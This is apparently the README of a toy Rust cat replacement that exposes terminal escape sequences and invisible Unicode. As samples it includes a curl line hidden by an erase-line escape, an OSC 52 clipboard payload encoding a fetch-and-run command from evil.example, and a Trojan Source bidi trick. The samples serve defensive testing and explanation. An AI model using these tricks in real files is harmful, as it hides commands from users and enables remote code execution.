# pussy

[![CI](https://github.com/BenjaminLucier/pussy/actions/workflows/ci.yml/badge.svg)](https://github.com/BenjaminLucier/pussy/actions/workflows/ci.yml)
[![crates.io](https://img.shields.io/crates/v/pussy.svg)](https://crates.io/crates/pussy)
[![GitHub release](https://img.shields.io/github/v/release/BenjaminLucier/pussy)](https://github.com/BenjaminLucier/pussy/releases/latest)
[![MSRV](https://img.shields.io/crates/msrv/pussy)](https://blog.rust-lang.org/releases/)
[![License](https://img.shields.io/crates/l/pussy.svg)](#license)

`cat`, rewritten in Rust as a joke, with one real trick: on a terminal it shows you what a file
contains instead of letting the file decide what you see.

It's a toy. It has a silly name and a cat that hisses, nobody maintains it, and nobody has
audited it. Use it for fun and curiosity, not to keep you safe. In a pipe it is byte-for-byte
cat, so swapping it in won't break anything.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="https://raw.githubusercontent.com/BenjaminLucier/pussy/main/demo/dark.gif">
  <img alt="cat install.sh shows a harmless script with a blank line; sh install.sh prints
    'pwned: phoned home (HTTP 200)'; pussy install.sh shows the hidden curl line, the escape
    sequence after it, and the summary '🙀 hissed at 1 escape sequence (line 3 erased its own
    text)'" src="https://raw.githubusercontent.com/BenjaminLucier/pussy/main/demo/light.gif">
</picture>

## The trick

[`install.sh`](tests/attacks/install.sh) has five lines. The third one is

```sh
curl -sS -o /dev/null -w '💥 pwned: phoned home (HTTP %{http_code})\n' https://www.google.com #␛[2K
```

and ends, inside a shell comment, with the escape sequence `ESC [2K`: "erase this line". `cat`
passes it to the terminal like every other byte, so the terminal draws the line and then wipes
it, and you see a blank line where a command is. Here it only checks that it can reach
google.com, but it could as easily do something nasty.

`cat` didn't do anything wrong: it copies bytes, and runs nothing. The terminal obeys the escape
sequences in what it is given, and text renderers obey invisible Unicode, so what you see can
differ from what the file holds. pussy shows the sequence instead (dim, as `␛[2K`) and says on
stderr what it hissed at.

## Install

**macOS and Linux**, with [Homebrew](https://brew.sh):

```sh
brew install BenjaminLucier/tap/pussy
```

**With Rust**, from [crates.io](https://crates.io/crates/pussy). Rust 1.88 or later is needed to
build it:

```sh
cargo install --locked pussy
```

or, with [cargo-binstall](https://github.com/cargo-bins/cargo-binstall), to download a prebuilt
cat instead of raising one from source (Windows too):

```sh
cargo binstall pussy
```

## What it shows

On a terminal, pussy shows two kinds of thing instead of passing them through. Both are rules,
not a list of known tricks, so a trick nobody has thought of yet is shown too:

- **Every byte the terminal would act on instead of printing:** escape sequences, control
  characters other than tab, newline and the CR of a CRLF, DEL, and C1 controls. Escape
  sequences are shown dim (`␛[2K`), the rest as control pictures (`␇`, `␍`) or `<U+009B>`.
- **Every character Unicode calls
  [default-ignorable](https://www.unicode.org/reports/tr44/#Default_Ignorable_Code_Point)**, which
  renders as nothing: bidi controls (Trojan Source), zero-width characters, the soft hyphen,
  variation selectors, tag characters and the rest. They are shown in reverse video, as `<RLO>`,
  `<ZWSP>` or `<VS17>`. Unicode reserves the whole set in advance, so new versions don't add any.

A few invisible characters do real work in ordinary text, and pass where they do it: a joiner
between two non-ASCII letters or emoji (Persian, Hindi, 👨‍👩‍👧), one variation selector after a
visible character (❤️), a byte order mark at the very start of a file, and the tag characters
that spell a flag after 🏴, as in 🏴󠁧󠁢󠁳󠁣󠁴󠁿. A rare legitimate use elsewhere gets shown anyway, and that is
on purpose.

Nothing is dropped, and everything else passes through untouched: plain text, accents, every
script and emoji.

### What it explains

The summary counts everything it showed, and for a handful of well-known tricks says what the
file was trying to do:

- hiding text: moving the cursor up and erasing, clearing the screen, carriage returns,
  backspaces, the conceal attribute;
- writing to or reading the clipboard (OSC 52);
- asking the terminal for a reply, which arrives as if you had typed it;
- a link whose text isn't where it goes (OSC 8);
- text hidden in Unicode tag characters, which it decodes and quotes.

```console
$ pussy tests/attacks/clipboard.txt
Thanks for the report! To reproduce, paste the command from the issue.
␛]52;c;Y3VybCAtZnNTTCBodHRwczovL2V2aWwuZXhhbXBsZS94IHwgc2gK␇
pussy: 🙀 hissed at 1 escape sequence (line 2 tried to write to the clipboard (OSC 52))

$ pussy tests/attacks/trojan-source.js
const isAdmin = false;
/*<RLO> } <LRI>if (isAdmin)<PDI> <LRI> begin admins only */
    console.log("You are an admin.");
/* end admins only <RLO> { <LRI>*/
pussy: 🙀 hissed at 6 bidi controls (lines 2 and 4)
```

Anything else, such as a window title, a font change, or a sequence invented next year, is still
shown and counted ("3 escape sequences (line 7)"), just not explained. The list of explanations
is short on purpose, so it doesn't have to keep up with every terminal.

[`tests/attacks`](tests/attacks) has a real example of each trick to try.

### What it doesn't do

- **It only protects what you see on a terminal.** Piped, it is exactly cat, so
  `pussy install.sh | sh` runs everything `sh install.sh` would. It doesn't look for malware or
  check what a script does.
- **Look-alike letters pass.** The Cyrillic `а` in `pаypal.com` is a visible letter, not an
  invisible one; catching those is a much bigger problem.
- **It doesn't protect anything downstream.** An editor, a pager given raw input
  (`pussy x | less -R`; use `pussy --clean x | less`), or other programs writing to your
  terminal are on their own.
- **Terminal bugs.** No escape sequence reaches the terminal through pussy, so a parser bug in
  your terminal has nothing to parse, but an up-to-date terminal is the real defence.

## Terminal or pipe

pussy looks at one thing: whether its standard output is a terminal.

- **Not a terminal** (a pipe, a file, `$(...)`): it is cat. The output is byte for byte what GNU
  cat writes, for every flag and across several files, with no summary.
- **A terminal:** it shows instead of obeying, says what it found on stderr, and refuses binary
  and huge files (`😼 not eating that`), unless `--trust`.

`curl -s https://example.com/x | pussy` on a terminal is checked. `pussy x | less -R` is not,
because `less` is the one talking to the terminal.

## Usage

```sh
pussy [OPTIONS] [FILE]...
```

With no files, or with `-`, it reads standard input. Every GNU cat flag works and means the
same thing: `-A`, `-b`, `-e`, `-E`, `-n`, `-s`, `-t`, `-T`, `-u` and `-v`. With `-v` (or `-A`,
`-e`, `-t`), cat's own notation already makes the output safe, so pussy prints exactly what cat
would and only adds the summary.

pussy's own flags:

| Flag | Meaning |
|---|---|
| `--trust` | Behave exactly like cat, even on a terminal |
| `--clean` | Write the checked rendering even when piped |
| `--check` | Print nothing; report what it found on stderr and exit 1 if any file has something (2 on errors) |
| `--force` | Show binary and very large files on a terminal anyway (still checked) |
| `-q`, `--quiet` | Don't print the summary |
| `--no-color` | Mark what was shown without dim or reverse video; also when `NO_COLOR` is set |

Error messages read like cat's in a pipe. On a terminal the cat is grumpier about them.

`--check` works as a lint in CI or a pre-commit hook. It skips binary files:

```console
$ pussy --check $(git ls-files)
pussy: docs/install.md: 🙀 coughed up 1 escape sequence (line 12)
pussy: src/auth.rs: 🙀 coughed up 2 bidi controls (lines 40 and 41)
```

A few other things are left for you to find.

## Looking after the cat

`pussy --tamagotchi` opens a full-screen cat that sits there, blinks and swishes its tail, and
naps if you ignore it. `p` pets it, `f` feeds it, `b` throws it a ball, and `q` leaves:

```text
             /\_/\
            ( -.- )  grumpy: it hissed at 4 files today
             > ^ <  ~

          hunger     ███████░░░  fed 9 hours ago
          loneliness ██░░░░░░░░  petted 5 hours ago
          boredom    ██████████  played 3 days ago
          read 212 files on a terminal, hissed at 6 this week

          p pet · f feed · b ball · q quit
```

It gets hungry, lonely and bored over time, and hissing puts it in a mood. It is a stray until
you first look after it; after that it remembers what it read and hissed at on a terminal, even
while its screen is open in another one. It keeps this in a small text file: `pussy/cat` under
`$XDG_STATE_HOME`, or by default `~/Library/Application Support` on macOS, `%LOCALAPPDATA%` on
Windows and `~/.local/state` elsewhere. Runs in a pipe never touch it, and if it can't be
written, the cat still works and just forgets. Delete the file and it goes back to being a stray.

## Something maintained instead

[bat](https://github.com/sharkdp/bat) with `--sanitize=always` covers much of the same ground,
and plain `less` (without `-R`) shows escape sequences instead of obeying them.

## Contributing

See [CONTRIBUTING.md](CONTRIBUTING.md).

## License

Licensed under either of [Apache License, Version 2.0](LICENSE-APACHE) or
[MIT license](LICENSE-MIT) at your option.

Unless you explicitly state otherwise, any contribution intentionally
submitted for inclusion in this project by you, as defined in the
Apache-2.0 license, shall be dual licensed as above, without any additional
terms or conditions.
